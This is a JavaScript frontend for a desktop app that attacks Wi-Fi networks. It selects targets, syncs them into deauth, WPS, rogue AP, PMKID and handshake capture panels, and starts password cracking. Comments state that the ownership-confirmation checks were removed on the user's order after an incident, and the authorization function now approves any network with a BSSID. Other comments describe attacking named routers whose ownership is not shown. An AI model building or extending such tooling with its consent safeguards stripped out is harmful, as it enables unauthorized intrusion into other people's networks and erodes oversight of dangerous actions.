import { invoke } from '@tauri-apps/api/core';
import { listen } from '@tauri-apps/api/event';
import { getVersion } from '@tauri-apps/api/app';
import { getCurrentWindow } from '@tauri-apps/api/window';
import { afterAttackPlan } from './attack-policy.js';

// ── State ────────────────────────────────────────────────────────────────
let activeTab = 'attack';
let logLines  = [];

// ── helpers ──────────────────────────────────────────────────────────────
const $  = id => document.getElementById(id);
// escapa texto Y atributos: el SSID viene del aire y puede contener
// <, >, " o ' (SSID ≤32 B); debe ser seguro en ambos contextos (revisión
// profunda 2026-12-10: XSS en renderHero + ruptura de data-* en la tabla).
const esc = s => String(s)
  .replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;')
  .replace(/"/g,'&quot;').replace(/'/g,'&#39;');
window.esc = esc;
// esc para atributos HTML: alias de esc (ya escapa comillas).
const escAttr = esc;
window.escAttr = escAttr;
// Confirmación de paso del flujo determinista: AUTO (sin modal; decisión
// heredada de E0-18 2026-11-27). El Modo IA se eliminó el 2026-12-10.
window.confirmStep = async function () { return true; };

// 1.0.118: origen de los .22000/.pcap que la app auto-rellena en los campos.
// Evita crackear material de OTRA red al cambiar de objetivo (medido
// 2026-12-12 12:21: atacando MIWIFI_APUM se reutilizó el PMKID de
// sagemcomDEF0 porque `ultra-hash`/`crack-hash` conservaban la ruta
// compartida de la captura anterior). El material pegado a mano NO se
// registra, así que se sigue respetando tal cual.
window._materialOrigin = window._materialOrigin || new Map();
function markMaterialOrigin(path, bssid, ssid) {
  const key = String(path || '').trim().toLowerCase();
  if (!key) return;
  window._materialOrigin.set(key, {
    bssid: String(bssid || '').toUpperCase(),
    ssid: String(ssid || ''),
  });
}
function materialOriginFor(path) {
  return window._materialOrigin.get(String(path || '').trim().toLowerCase()) || null;
}
// Misma regla que el backend: cuenta el mismo BSSID o el mismo SSID (banda
// gemela del mismo equipo). Sin datos comparables (ataque solo-material) se
// acepta para no romper el flujo Pwnagotchi/externo.
function materialBelongsToTarget(path, bssid, ssid) {
  const org = materialOriginFor(path);
  if (!org) return true;
  const tb = String(bssid || '').toUpperCase();
  const ts = String(ssid || '');
  const bssidComparable = !!(org.bssid && tb);
  const ssidComparable = !!(org.ssid && ts);
  if (bssidComparable && org.bssid === tb) return true;
  if (ssidComparable && org.ssid === ts) return true;
  if (!bssidComparable && !ssidComparable) return true;
  return false;
}
function shouldDropMaterial(path, bssid, ssid) {
  return !!(path && (bssid || ssid) && !materialBelongsToTarget(path, bssid, ssid));
}
// Limpia los campos de material que apunten a una ruta descartada.
function forgetMaterialPath(path) {
  const key = String(path || '').trim().toLowerCase();
  if (!key) return;
  ['ultra-hash', 'crack-hash', 'crackx-hash', 'insp-hash', 'convert-native-pcap'].forEach((id) => {
    const node = $(id);
    if (node && String(node.value || '').trim().toLowerCase() === key) node.value = '';
  });
}
// ── fin material origin ──

function el(tag, cls, html) {
  const e = document.createElement(tag);
  if (cls) e.className = cls;
  if (html !== undefined) e.innerHTML = html;
  return e;
}

// RENDIMIENTO (3 niveles de defensa; bug real: «lanzo ataque → voy a Consola →
// ya no puedo volver»):
//  1) Nada de `textContent +=` (recopia TODO el texto en cada línea): un nodo
//     por entrada + cap estricto de nodos en el DOM.
//  2) El pintado se agrupa por frame (requestAnimationFrame): una ráfaga de 500
//     líneas cuesta UN lote de nodos y UN scroll, no 500 de cada uno.
//  3) Si el tab Consola está OCULTO no se toca el DOM: solo se guarda el
//     historial y se reconstruye al abrir el tab. Antes cada evento de un ataque
//     en marcha pintaba en un panel invisible y el hilo de UI se saturaba, así
//     que los clics del sidebar dejaban de responder (no se podía volver).
const LOG_MAX_LINES = 5000;   // historial y nodos máximos en #cv (verbose real: sin recorte)
const MAX_NO_CLIENT_CYCLES = 5; // después de N cycles sin STAs detectados, se da por concluido el objetivo actual
const MAX_CHANNEL_MISS_CYCLES = 5; // N cycles con RX vivo pero sin beacons del objetivo → parar (AP en 5 GHz/otro canal)
const LOG_PAINT_MAX = 1000;   // entradas incrementales máximas por frame
const LOG_COLORS = { error: '#f07178', warn: '#e6b455', ok: '#7dcf8e', linux: '#79c0ff' };

let _logHist = [];           // [{ line, level }] — historial (fuente del redibujado)
let _logPending = [];        // entradas pendientes de pintar en #cv
let _logFlushQueued = false;
let _liveBuf = '';           // salida viva acumulada para el panel #live-cv
let _liveColor = '#b8b8d0';
let _liveFlushQueued = false;
let _cvDirty = false;        // hay historial sin pintar en #cv

const _scrollQueued = new Set();
function queueScroll(elm) {
  if (!elm || _scrollQueued.has(elm)) return;
  _scrollQueued.add(elm);
  const flush = () => {
    _scrollQueued.delete(elm);
    try { elm.scrollTop = elm.scrollHeight; } catch { /* noop */ }
  };
  if (typeof requestAnimationFrame === 'function') requestAnimationFrame(flush);
  else setTimeout(flush, 100);
}

// Programador a PRUEBA DE ATASCOS: ejecuta `fn` en el próximo frame Y como
// respaldo por setTimeout(200ms). Si requestAnimationFrame no dispara (webview
// sin composición, ventana ocluida, hilo saturado), el timeout garantiza el
// volcado. Evita la "cola pegada": una bandera `queued` que nunca se resetea
// hacía que dejara de salir stdout y la UI pareciera muerta (incl. rescan).
function _scheduleFlush(fn) {
  let done = false;
  const run = () => { if (done) return; done = true; fn(); };
  if (typeof requestAnimationFrame === 'function') requestAnimationFrame(run);
  setTimeout(run, 200);
}

// Reconstruye #cv completo desde el historial (una sola pasada de DOM).
function _renderConsoleTail() {
  const cv = $('cv');
  // Si #cv no existe, NO se descarta el historial: se reintenta más tarde.
  if (!cv) { _cvDirty = true; return; }
  _logPending.length = 0;
  _cvDirty = false;
  const frag = document.createDocumentFragment();
  for (const e of _logHist) {
    const div = document.createElement('div');
    div.textContent = e.line;
    if (LOG_COLORS[e.level]) div.style.color = LOG_COLORS[e.level];
    frag.appendChild(div);
  }
  cv.textContent = '';
  cv.appendChild(frag);
  queueScroll(cv);
}

function _paintConsole() {
  const cv = $('cv');
  // Sin #cv no se pinta, pero tampoco se tiran las entradas pendientes.
  if (!cv) { _cvDirty = true; return; }
  if (!$('tab-attack')?.classList.contains('active')) {
    // Historial vive en el tab Atacar: si no está visible, cero trabajo de
    // layout; se redibuja al abrir el tab.
    if (_logPending.length) { _logPending.length = 0; _cvDirty = true; }
    return;
  }
  if (_logPending.length > LOG_PAINT_MAX) {
    // Ráfaga muy grande: redibujado completo (más barato que 1000 appendChild).
    _logPending.length = 0;
    _cvDirty = true;
  }
  if (_cvDirty) { _renderConsoleTail(); return; }
  if (_logPending.length) {
    const frag = document.createDocumentFragment();
    for (const e of _logPending.splice(0)) {
      const div = document.createElement('div');
      div.textContent = e.line;
      if (LOG_COLORS[e.level]) div.style.color = LOG_COLORS[e.level];
      frag.appendChild(div);
    }
    cv.appendChild(frag);
    while (cv.childNodes.length > LOG_MAX_LINES) cv.removeChild(cv.firstChild);
    queueScroll(cv);
  }
}

function _flushLog() {
  _logFlushQueued = false;
  _paintConsole();
  queueScroll($('console-lines')); // consola única: mantener el scroll abajo
  const mini = $('mini-cv');
  if (mini && logLines.length && $('tab-scan')?.classList.contains('active')) {
    mini.textContent = logLines.slice(-3).join('\n');
    queueScroll(mini);
  }
}
function _queueLogFlush() {
  if (_logFlushQueued) return;
  _logFlushQueued = true;
  _scheduleFlush(_flushLog);
}

function log(msg, level = 'info') {
  const now = new Date().toLocaleTimeString('es-ES', { hour12: false });
  const line = `[${now}] [${level.toUpperCase()}] ${msg}`;
  logLines.push(line);
  if (logLines.length > LOG_MAX_LINES) logLines.splice(0, logLines.length - LOG_MAX_LINES);
  _logHist.push({ line, level });
  if (_logHist.length > LOG_MAX_LINES) _logHist.splice(0, _logHist.length - LOG_MAX_LINES);
  _logPending.push({ line, level });
  if (_logPending.length > LOG_MAX_LINES) _logPending.splice(0, _logPending.length - LOG_MAX_LINES);
  _queueLogFlush();
  _persistLogs();
  console.log(line);
}
window.log = log;
window.exportLogs = async function () {
  const lines = _logHist.map((e) => e.line);
  if (!lines.length) { log('[logs] no hay logs para exportar.', 'warn'); return false; }
  try {
    const r = await window.__invoke('export_console_log', { lines });
    log('[logs] exportado a ' + (typeof r === 'string' ? r : (r && r.path) || r), 'ok');
    return true;
  } catch (e) {
    log('[logs] export falló: ' + e, 'error');
    return false;
  }
};
window.__flushLog = _flushLog;
window.__renderConsoleTail = _renderConsoleTail;

// ── Persistencia de logs entre recargas (no se pierde al reiniciar la UI) ────
// Requisito: recargar/reiniciar la UI (incl. botón derecho) NO borra los logs.
const LOG_PERSIST_KEY = 'uifipill.log.v1';
const LOG_PERSIST_MAX = 2000;
function _persistLogs() {
  try {
    const data = _logHist.slice(-LOG_PERSIST_MAX);
    localStorage.setItem(LOG_PERSIST_KEY, JSON.stringify(data));
  } catch (e) { /* localStorage no disponible/lleno: no romper el log */ }
}
function _restorePersistedLogs() {
  try {
    const raw = localStorage.getItem(LOG_PERSIST_KEY);
    if (!raw) return;
    const arr = JSON.parse(raw);
    if (!Array.isArray(arr) || !arr.length) return;
    // semilla inicial: historial previo + separador
    _logHist = arr.slice(-LOG_PERSIST_MAX);
    logLines = _logHist.map((e) => e.line);
    const cv = $('cv');
    if (cv) { _renderConsoleTail(); }
    // no reimprimir pendientes
    _logPending.length = 0; _cvDirty = false;
  } catch (e) { /* ignorar persistencia rota */ }
}

// Captura global de errores: cualquier excepción no manejada queda en la consola
// de la UI en vez de romper en silencio el clic de tabs/botones.
window.addEventListener('error', (ev) => {
  try { log(`JS error: ${ev.message} @ ${ev.filename?.split('/').pop()}:${ev.lineno}`, 'error'); } catch { /* noop */ }
});
window.addEventListener('unhandledrejection', (ev) => {
  try { log(`Promise rechazada: ${ev.reason}`, 'error'); } catch { /* noop */ }
});

// Consola única: un solo botón limpia/copia los flujos (verbose + historial).
window.clearAllConsoles = function () {
  try { window.clearConsole(); } catch {}
  try { window.clearLive(); } catch {}
  log('Consola única limpiada.', 'info');
};
window.copyAllConsoles = async function () {
  const el = $('console-lines');
  const txt = el ? (el.innerText || el.textContent || '') : '';
  try {
    await navigator.clipboard.writeText(txt);
    log('[consola] Copiado todo (' + txt.length + ' chars)', 'ok');
  } catch (e) { log('[consola] Error al copiar: ' + e, 'error'); }
};

window.clearConsole = function clearConsole() {
  logLines = [];
  _logHist = [];
  _logPending = [];
  _cvDirty = false;
  try { localStorage.removeItem(LOG_PERSIST_KEY); } catch (e) {}
  const cv = $('cv');
  if (cv) cv.textContent = '';
};
window.copyConsole = function copyConsole() {
  const cv = $('cv');
  const txt = cv ? cv.textContent : '';
  navigator.clipboard.writeText(txt).then(() => log('[consola] Historial copiado (' + txt.length + ' chars)', 'ok'))
    .catch(e => log('[consola] Error al copiar: ' + e, 'error'));
};

// Mini consola del tab Escanear: plegable para recuperar altura útil de la tabla
// (en ventanas bajas la tabla se quedaba en 2-3 filas visibles).
window.toggleMiniConsole = function () {
  const wrap = $('mini-wrap');
  const btn = $('mini-toggle');
  if (!wrap) return;
  const collapsed = wrap.classList.toggle('collapsed');
  if (btn) btn.innerHTML = collapsed ? '&#9654;' : '&#9660;';
  if (btn) btn.title = collapsed ? 'Mostrar salida rápida' : 'Ocultar salida rápida';
  if (!collapsed) {
    const mini = $('mini-cv');
    if (mini) queueScroll(mini);
  }
};

// ── Row selection ────────────────────────────────────────────────────────────
window.selectNetwork = function (bssid, ssid, signal, channel, security) {
  if (!bssid) { log('Red sin BSSID, no se puede seleccionar.', 'warn'); return; }

  const bar = document.getElementById('scan-attack-bar');
  const sabSsid = document.getElementById('sab-ssid');
  const sabMeta = document.getElementById('sab-meta');
  if (bar) bar.style.display = 'flex';
  if (sabSsid) sabSsid.textContent = `${ssid || 'Red oculta'}`;
  const baseMeta = `${bssid} · ${signal ? signal + '%' : 'señal n/d'} · CH ${channel}${window.bandOfChannel(channel) ? ' (' + window.bandOfChannel(channel) + ')' : ''} · ${security}`;
  if (sabMeta) {
    sabMeta.textContent = baseMeta;
    // Base fija para no acumular «N cliente(s)» al repetir mediciones (B6).
    sabMeta.dataset.base = baseMeta;
  }

  const attackBssid = document.getElementById('attack-bssid');
  if (attackBssid) {
    const opt = Array.from(attackBssid.options).find(o => o.value === bssid);
    if (opt) opt.selected = true;
  }

  document.querySelectorAll('#net-tbody tr').forEach(r => r.classList.remove('selected'));
  try {
    const row = document.querySelector(`#net-tbody tr[data-bssid="${CSS.escape(bssid)}"]`);
    if (row) row.classList.add('selected');
  } catch (e) {
    log(`selectNetwork: error resaltando fila: ${e}`, 'error');
  }

  log(`Seleccionada: ${ssid || 'Red oculta'} (${bssid}) · ${signal}% · CH ${channel}` +
      (window.bandOfChannel(channel) ? ` · ${window.bandOfChannel(channel)}` : ''), 'info');

  const autoBssid = document.getElementById('auto-bssid');
  if (autoBssid) autoBssid.value = bssid;

  syncTargetEverywhere(bssid, ssid, channel);
  profileTarget(bssid);
  renderTargetBar();
  // Seleccionar una red = enfocar objetivo, NO iniciar TX (se mantiene tras
  // eliminar los avisos de propiedad, cont.60). No se llama checkPmfGate ni
  // startHunter aquí; el ataque arranca al pulsar Atacar en `simpleAttack`,
  // `startHunter`, `aicHandshake`, `huntAllNetworks`, etc.
  const prev = window._hunterTarget;
  // «Cambio» también contra el cazador AIC: re-seleccionar la MISMA red no
  // debe apagar su flag ni pedirle parada (bug medido 2026-12-10 16:21: el
  // flag caía a false y Atacar rebotaba pese al guard de espera del cazador).
  const aicPrev = window._aicHuntTarget;
  const sameB = (x) => !!x && String(x.bssid || '').toUpperCase() === String(bssid).toUpperCase();
  const changed = !sameB(prev) && !sameB(aicPrev);
  // E0-29 bis (usuario): cazador DIRIGIDO — sigue solo a la última red
  // válida. Al cambiar de objetivo se cortan barrido/auto-crack anteriores.
  // Captura reutilizable: si ya teníamos .22000 del objetivo ANTERIOR, no
  // vale para la red NUEVA -> no se hereda ni se lanza crack sobre él.
  if (changed) {
    // 1.0.118: al cambiar de objetivo, el material auto-rellenado de la red
    // anterior NO se hereda (causa del crack de sagemcomDEF0 como MIWIFI).
    // Se limpian solo las rutas que la app marcó como suyas; lo pegado a mano
    // se conserva (materialOriginFor === null).
    const limpiados = [];
    ['ultra-hash', 'crack-hash', 'crackx-hash', 'insp-hash', 'convert-native-pcap'].forEach((id) => {
      const node = $(id);
      if (!node) return;
      const v = String(node.value || '').trim();
      if (v && shouldDropMaterial(v, bssid, ssid)) { node.value = ''; limpiados.push(v); }
    });
    if (limpiados.length) {
      log('[material] Campos de hash/captura limpiados al cambiar de objetivo (eran de otra red): ' + limpiados.length + '.', 'warn');
    }
    // 1.0.118: un ataque manual en curso no puede seguir "vivo" hacia el nuevo
    // objetivo: se aborta de verdad (waiter resuelto) para que no quede el
    // «Ya hay un ataque en curso» ni un plan/hashcat solapado al relanzar.
    if (window._simpleOrchestrating || currentAttackId) {
      log('[safety] Cambio de objetivo: se aborta el ataque manual en curso y no se hereda al nuevo objetivo.', 'warn');
      window._simpleStop = true;
      try { if (window._resolveAttackWaiters) window._resolveAttackWaiters(); } catch (e) {}
    }
    if (window._autoCrackTried) window._autoCrackTried.clear(); // M-13: nuevo objetivo → volver a intentar
    window._aicHuntStopRequested = true; // parar bucle AIC del objetivo anterior
    window._aicHuntActive = false;
    if (window._huntAllRunning) {
      window._huntAllStop = true;
      log('[cazador-masivo] parado: cambio de objetivo a ' + bssid + '.', 'info');
    }
    if (currentAttackId === 'crack_plan') {
      log('[cazador] cambio de objetivo: cancelando el auto-crack anterior.', 'info');
      try { const p = window.__invoke('crack_plan_cancel'); if (p && p.catch) p.catch(() => {}); } catch (e) {}
      if (currentAttackId === 'crack_plan') currentAttackId = null;
      setAttackRunning(false);
    }
    if (window._hunterActive) {
      log('[cazador] objetivo cambiado a ' + bssid + '; caza anterior detenida. No se relanza automáticamente.', 'info');
      stopHunter('cambio de objetivo');
    }
    log('[safety] Objetivo seleccionado; no se inicia TX por selección. Pulsa Atacar para atacar.', 'info');
  }

  window.showTab('attack');
};

// ── Objetivo de ataque: SIN avisos de propiedad (decisión usuario 2026-12-08) ──
// El usuario (orquestador supremo) ordenó eliminar los diálogos/checkboxes de
// confirmación de propiedad D-19 tras ser informado del incidente cont.51
// (ver memory.md cont.60 y spec/03 D-19 REVOCADA). Esto NO reabre el disparo
// por selección: `selectNetwork` sigue sin iniciar TX; hace falta pulsar
// Atacar. `ensureAttackTargetAuthorized` queda como punto único de paso
// (guardia central `__invoke` incluida): registra/loguea el objetivo
// SSID+BSSID+banda+canal+acción y solo bloquea si falta el BSSID.
// Revocable con `window.revokeAttackTarget(bssid, ssid)`/`revokeAllAttackTargets`;
// el cracking offline no pasa por aquí.
window._attackTargetAuthorization = Object.create(null);

function attackTargetKey(bssid, ssid) {
  const b = String(bssid || '').trim().replace(/-/g, ':').toUpperCase();
  const s = String(ssid || '').trim().toLowerCase();
  return b + '|' + s;
}
window._attackTargetKey = attackTargetKey;

function attackTargetInfo(opts = {}) {
  const bssid = String(opts.bssid || opts.targetBssid || '').trim().replace(/-/g, ':').toUpperCase();
  const ssid = String(opts.ssid || opts.targetSsid || '').trim();
  const ch = parseInt(opts.channel || opts.ch || opts.chNumber, 10) || 0;
  const freq = parseInt(opts.freq || opts.freqMhz || opts.frequency, 10) ||
    (window.channelToFreqMhz && ch ? window.channelToFreqMhz(ch) : 0);
  let band = '?';
  if (freq) band = freq >= 4900 ? '5 GHz' : '2.4 GHz';
  else if (window.bandOfChannel && ch) band = window.bandOfChannel(ch) || '?';
  return { bssid, ssid, channel: ch, freq, band };
}

window.ensureAttackTargetAuthorized = async function (opts = {}) {
  // Sin avisos de propiedad (decisión usuario 2026-12-08, cont.60): NO hay
  // diálogo ni confirmación. Se registra/loguea el objetivo como punto único
  // de paso y solo se bloquea si falta el BSSID (objetivo inválido, no un
  // aviso de propiedad). El disparo sigue exigiendo pulsar Atacar: seleccionar
  // una red no inicia TX (`selectNetwork`).
  const t = attackTargetInfo(opts);
  const source = String(opts.source || opts.origin || 'ataque').trim() || 'ataque';
  if (!t.bssid) { log('[safety] Ataque bloqueado: BSSID objetivo vacío.', 'error'); return false; }
  const key = attackTargetKey(t.bssid, t.ssid);
  window._attackTargetAuthorization[key] = { ...t, source, authorizedAt: new Date().toISOString() };
  log('[safety] Objetivo ' + t.ssid + ' ' + t.bssid + ' CH' + (t.channel || '?') + ' ' + t.band + ' (' + source + ').', 'ok');
  return true;
};

window.isAttackTargetAuthorized = function (bssid, ssid) {
  return !!window._attackTargetAuthorization[attackTargetKey(bssid, ssid)];
};
window.revokeAttackTarget = function (bssid, ssid) { delete window._attackTargetAuthorization[attackTargetKey(bssid, ssid)]; };
window.revokeAllAttackTargets = function () { window._attackTargetAuthorization = Object.create(null); };
window.listAuthorizedAttackTargets = function () { return Object.values(window._attackTargetAuthorization); };

// ── Sincroniza el objetivo seleccionado a TODAS las tarjetas de ataque ────
// Al elegir una red (fila del scan o dropdown), BSSID/SSID/canal se copian a
// keygen, WPS, deauth, fakeauth, ARP, chopchop, frag, latte, rogue, airodump,
// WSL y connect. Nada de rellenar a mano ni pulsar «Usar objetivo» una a una.
window.syncTargetEverywhere = function (bssid, ssid, channel) {
  const ch = parseInt(channel);
  let filled = 0;
  const setB = id => { const el = $(id); if (el) { el.value = bssid || ''; filled++; } };
  const setS = id => { const el = $(id); if (el) { el.value = ssid; filled++; } };
  // Respeta min/max del input (p. ej. wsl-chan solo 2.4 GHz 1-14).
  const setCh = id => {
    const el = $(id); if (!el || !(ch >= 1)) return;
    const min = parseInt(el.min), max = parseInt(el.max);
    if (!isNaN(min) && ch < min) return;
    if (!isNaN(max) && ch > max) return;
    el.value = ch; filled++;
  };

  // BSSID en todas las tarjetas que lo piden
  ['fakeauth-bssid','deauth-bssid','arpreply-bssid','chopchop-bssid','frag-bssid',
   'latte-bssid','wpspbc-bssid','pixie-bssid','rogue-bssid','airodump-bssid',
   'wsl-bssid','keygen-bssid','wpa3-bssid','usbraw-bssid','aic-bssid',
  ].forEach(setB);

  // SSID donde aplica (solo si la red no está oculta)
  if (ssid) {
    ['keygen-ssid','conn-ssid','et-ssid','wpa3-ssid','handshake-essid','rogue-essid',
     'usbraw-ssid','aic-ssid',
    ].forEach(setS);
  }

  // Canal del AP objetivo (la radio Windows no salta de canal: operar en el suyo)
  ['pmkid-chan','handshake-chan','wps-chan','wpspbc-chan','pixie-chan','wash-chan',
   'et-chan','wpa3-chan','rogue-chan','beacon-chan','wsl-chan','airodump-chan',
   'usbraw-chan',
  ].forEach(setCh);

  // Panel AIC8800D80: trabaja con MHz, no con número de canal.
  const aicFreq = $('aic-freq');
  if (aicFreq && ch >= 1) {
    const f = window.channelToFreqMhz(ch);
    if (f) { aicFreq.value = f; filled++; }
  }

  // Objetivo visible en la tarjeta WPS PIN (siempre sincronizado aquí).
  const wtxt = $('wps-target-txt');
  if (wtxt) {
    wtxt.textContent = bssid
      ? `${ssid || '(sin ESSID)'} · ${bssid}${ch >= 1 ? ' · CH ' + ch : ''}`
      : '— sin seleccionar —';
    wtxt.style.color = bssid ? 'var(--text)' : 'var(--muted)';
  }

  const _bnd = window.bandOfChannel(ch);
  log(`Objetivo sincronizado en ${filled} campos de ataque (BSSID${ssid ? ' + SSID' : ''}${ch >= 1 ? ' + CH' + ch + (_bnd ? ' · ' + _bnd : '') : ''}).`, 'info');
};

// Cambio en el dropdown de objetivo del tab de ataque: sincroniza todo + perfila.
window.onTargetChange = function () {
  const v = $('attack-bssid')?.value;
  if (!v) { renderTargetBar(); return; }
  const n = lastNets.find(x => (x.bssid || '').toUpperCase() === v.toUpperCase());
  syncTargetEverywhere(v, n?.ssid, n?.channel);
  profileTarget(v);
  renderTargetBar();
};

// ── Perfilador de objetivo (solo lectura) ─────────────────────────────────
const VERDICT_COLORS = {
  open: 'var(--green)', wep: 'var(--yellow)', wpa_legacy: 'var(--yellow)',
  wpa2_psk: 'var(--accent)', transition: 'var(--orange)', wpa3_sae: 'var(--red)',
  enterprise: 'var(--gray)', unknown: 'var(--gray)',
};
const BADGE_LABELS = {
  'windows-ok': '✓ Windows', 'linux-required': '⚠ requiere Linux',
  'exito-alto': 'éxito alto', 'exito-medio': 'éxito medio',
  'exito-bajo': 'éxito bajo', 'exito-nulo': 'sin vía',
};

async function profileTarget(bssid) {
  const box = document.getElementById('target-verdict');
  const retryKey = String(bssid || '').toUpperCase();
  const reqSeq = (window._profileReqSeq || 0) + 1; // F5 cont.88: token monotónico
  window._profileReqSeq = reqSeq;
  const currentBssid = () => String(valOrEmpty(($('attack-bssid') || {}).value)).toUpperCase();
  const curMismatch = () => { const cur = currentBssid(); return !!cur && cur !== retryKey; }; // no pisar B con A tardío
  if (!bssid) {
    if (box) box.style.display = 'none';
    window._profile = null;
    clearRecommendations();
    return;
  }
  // Al cambiar de objetivo se ocultan las recomendaciones/veredicto del anterior
  // hasta que llegue el perfil nuevo (evita recs de otra red a mitad de cambio).
  const stale = !window._profile ||
    (window._profile.bssid || '').toUpperCase() !== retryKey;
  if (stale) {
    window._profile = null;
    clearRecommendations();
    if (box) box.style.display = 'none';
  }
  try {
    const p = await window.__invoke('profile_target', { bssid });
    // F5 cont.88: solo la respuesta más reciente Y del BSSID seleccionado
    // puede tocar _profile, recomendaciones, veredicto u ocultación.
    if (reqSeq !== window._profileReqSeq || curMismatch()) return;
    const cur = currentBssid();
    if (cur && cur !== retryKey) return;
    // No dejar que una respuesta de A sobrescriba B; si `cur` vacío, la
    // respuesta sigue siendo la petición válida más reciente.
    window._profile = p;
    // Reset global histórico + contador por clave BSSID.
    window._profileRetryCount = 0;
    window._profileRetryFor = null;
    if (!window._profileRetryForKeys) window._profileRetryForKeys = Object.create(null);
    if (!window._profileRetryCountsByKey) window._profileRetryCountsByKey = Object.create(null);
    window._profileRetryForKeys[retryKey] = 0;
    window._profileRetryCountsByKey[retryKey] = 0;
    renderProfile(p);
  } catch (e) {
    // Un rechazo viejo no puede borrar/ocultar el perfil de otro objetivo.
    if (reqSeq !== window._profileReqSeq || curMismatch()) return;
    const cur = currentBssid();
    if (cur && cur !== retryKey) return;
    // «No visible» también ocurre recién restaurada la antena (el driver
    // tarda unos segundos en re-enumerar para netsh): reintentar con
    // backoff en ambos casos en vez de declarar el BSSID invisible (cont. 75).
    const retryable = window._aicBusy || /no visible/i.test(String(e));
    if (!window._profileRetryForKeys) window._profileRetryForKeys = Object.create(null);
    if (!window._profileRetryCountsByKey) window._profileRetryCountsByKey = Object.create(null);
    const keyRetryActive = !!window._profileRetryForKeys[retryKey];
    // 1.0.107: una llamada duplicada mientras la cadena está activa NO
    // incrementa el presupuesto (antes ~40 re-clics lo agotaban con ~1
    // ronda real gastada) ni toca estado visible.
    if (retryable && keyRetryActive) return;
    const keyCount = retryable ? ((window._profileRetryCountsByKey[retryKey] || 0) + 1) : 0;
    window._profileRetryCountsByKey[retryKey] = keyCount;
    // 1.0.105: tras una sesión AIC la re-enumeración de netsh puede tardar
    // >30 s (medido 2026-12-10: restaurado 22:36:53, aún ciego a las
    // 22:37:25 con 10 reintentos agotados). Mientras el fin de captura AIC
    // sea reciente (<120 s), presupuesto amplio (40 rondas ≈120 s); si no, 10.
    const recentAicEnd = window._aicLastCaptureEnd && (Date.now() - window._aicLastCaptureEnd < 120000);
    const maxRounds = recentAicEnd ? 40 : 10;
    if (retryable && keyCount <= maxRounds) {
      window._profileRetryForKeys[retryKey] = 1;
      window._profileRetry = true; // compat histórico
      window._profileRetryFor = retryKey; // compat histórico
      // 1.0.105: un solo aviso por cadena (antes 10 líneas idénticas).
      if (keyCount === 1) log('[perfil] antena aún no visible para netsh (captura pasiva o re-enumerando tras restaurar); reintentando el perfil en unos segundos…', 'info');
      let tries = 0;
      const retry = () => {
        tries++;
        const curRetry = String(valOrEmpty(($('attack-bssid') || {}).value)).toUpperCase();
        if (curRetry !== retryKey) { window._profileRetryForKeys[retryKey] = 0; return; }
        if (window._aicBusy && tries < 40) { setTimeout(retry, 3000); return; }
        window._profileRetryForKeys[retryKey] = 0;
        if (window._profileRetryFor === retryKey) { window._profileRetry = false; window._profileRetryFor = null; }
        if (curRetry === retryKey) window.profileTarget(bssid);
      };
      setTimeout(retry, 3000);
      return;
    }
    // 1.0.107: cadena agotada -> contador a cero para que la próxima
    // selección del mismo BSSID nazca fresca (y el aviso único se rearme).
    window._profileRetryCountsByKey[retryKey] = 0;
    log(`Perfilador: ${e}`, 'warn');
    if (box) box.style.display = 'none';
    clearRecommendations();
  }
}
window.profileTarget = profileTarget;

function renderProfile(p) {
  const box = document.getElementById('target-verdict');
  if (!box || !p) return;
  // Carrera de perfiles: si mientras cargaba el usuario cambió de objetivo,
  // la respuesta corresponde a otra red → se descarta (no pintar nada viejo).
  const cur = valOrEmpty($('attack-bssid')?.value);
  if (cur && (p.bssid || '').toUpperCase() !== cur.toUpperCase()) return;
  const color = VERDICT_COLORS[p.verdict] || 'var(--gray)';
  box.style.display = 'block';
  box.style.borderColor = color;
  document.getElementById('verdict-title').textContent = p.title;
  document.getElementById('verdict-title').style.color = color;
  document.getElementById('verdict-detail').textContent = p.detail;
  document.getElementById('verdict-meta').textContent =
    `${p.ssid} · ${p.bssid} · ${p.auth}/${p.cipher} · CH ${p.channel ?? '?'} · ${p.signal ?? '?'}% · WPS:${p.wps} · MFP:${p.mfp}`;
  const badges = document.getElementById('verdict-badges');
  badges.innerHTML = (p.badges || []).map(b =>
    `<span style="font-size:10.5px;font-weight:600;border:1px solid ${color}55;color:${color};border-radius:99px;padding:2px 10px">${esc(BADGE_LABELS[b] || b)}</span>`
  ).join('');
  renderTargetBar(); // el veredicto compacto de la barra sticky se actualiza
  renderRecommendations(p);
  renderSectionNA(p);
  renderHero();
}

// ── Barra de objetivo fija (sticky) del tab Ataque ─────────────────────
// Primer hijo de .attack-body: SSID·BSSID·CH·seguridad·señal + veredicto
// compacto + acciones directas, SIEMPRE visibles al hacer scroll. Se repinta
// en cada cambio de objetivo (fila del scan, dropdown, wash) y cuando llega
// el perfil (renderProfile). Sin objetivo → oculta.
function renderTargetBar() {
  const bar = $('atk-target-bar');
  const bssid = valOrEmpty($('attack-bssid')?.value);
  // Barra simple del tab Ataque: refleja el objetivo seleccionado (bug: antes
  // nunca se actualizaba y siempre decía "Objetivo: —").
  const simpleLabel = $('simple-target-label');
  const simpleMeta = $('simple-target-meta');
  if (!bssid) {
    if (bar) bar.style.display = 'none';
    if (simpleLabel) simpleLabel.textContent = 'Objetivo: —';
    if (simpleMeta) simpleMeta.textContent = 'Selecciona una red en Escanear (clic en la fila). Si no, se intentará la más fuerte.';
    renderHero();
    return;
  }
  const n = (typeof lastNets !== 'undefined' ? lastNets : []).find(
    x => (x.bssid || '').toUpperCase() === bssid.toUpperCase());
  const p = window._profile;
  const prof = (p && (p.bssid || '').toUpperCase() === bssid.toUpperCase()) ? p : null;
  const ssid = n?.ssid || prof?.ssid || 'Red oculta';
  const ch   = n?.channel ?? prof?.channel ?? '?';
  const sig  = n?.signal != null ? `${n.signal}%`
             : (prof?.signal != null ? `${prof.signal}%` : 'señal n/d');
  const sec  = n?.security || (prof ? `${prof.auth}/${prof.cipher}` : 'seguridad n/d');
  if (bar) {
    bar.style.display = 'flex';
    const sEl = $('atb-ssid');
    if (sEl) { sEl.textContent = ssid; sEl.title = ssid; }
    const mEl = $('atb-meta');
    if (mEl) {
      const meta = `${bssid} · CH ${ch} · ${sec} · ${sig}`;
      mEl.textContent = meta;
      mEl.title = meta;
    }
    const vEl = $('atb-verdict');
    if (vEl) {
      if (prof) {
        vEl.textContent = prof.title;
        vEl.title = prof.detail || prof.title;
        vEl.style.color = VERDICT_COLORS[prof.verdict] || 'var(--gray)';
        vEl.style.display = '';
      } else {
        vEl.textContent = '';
        vEl.style.display = 'none';
      }
    }
  }
  if (simpleLabel) simpleLabel.textContent = `Objetivo: ${ssid} · ${bssid}`;
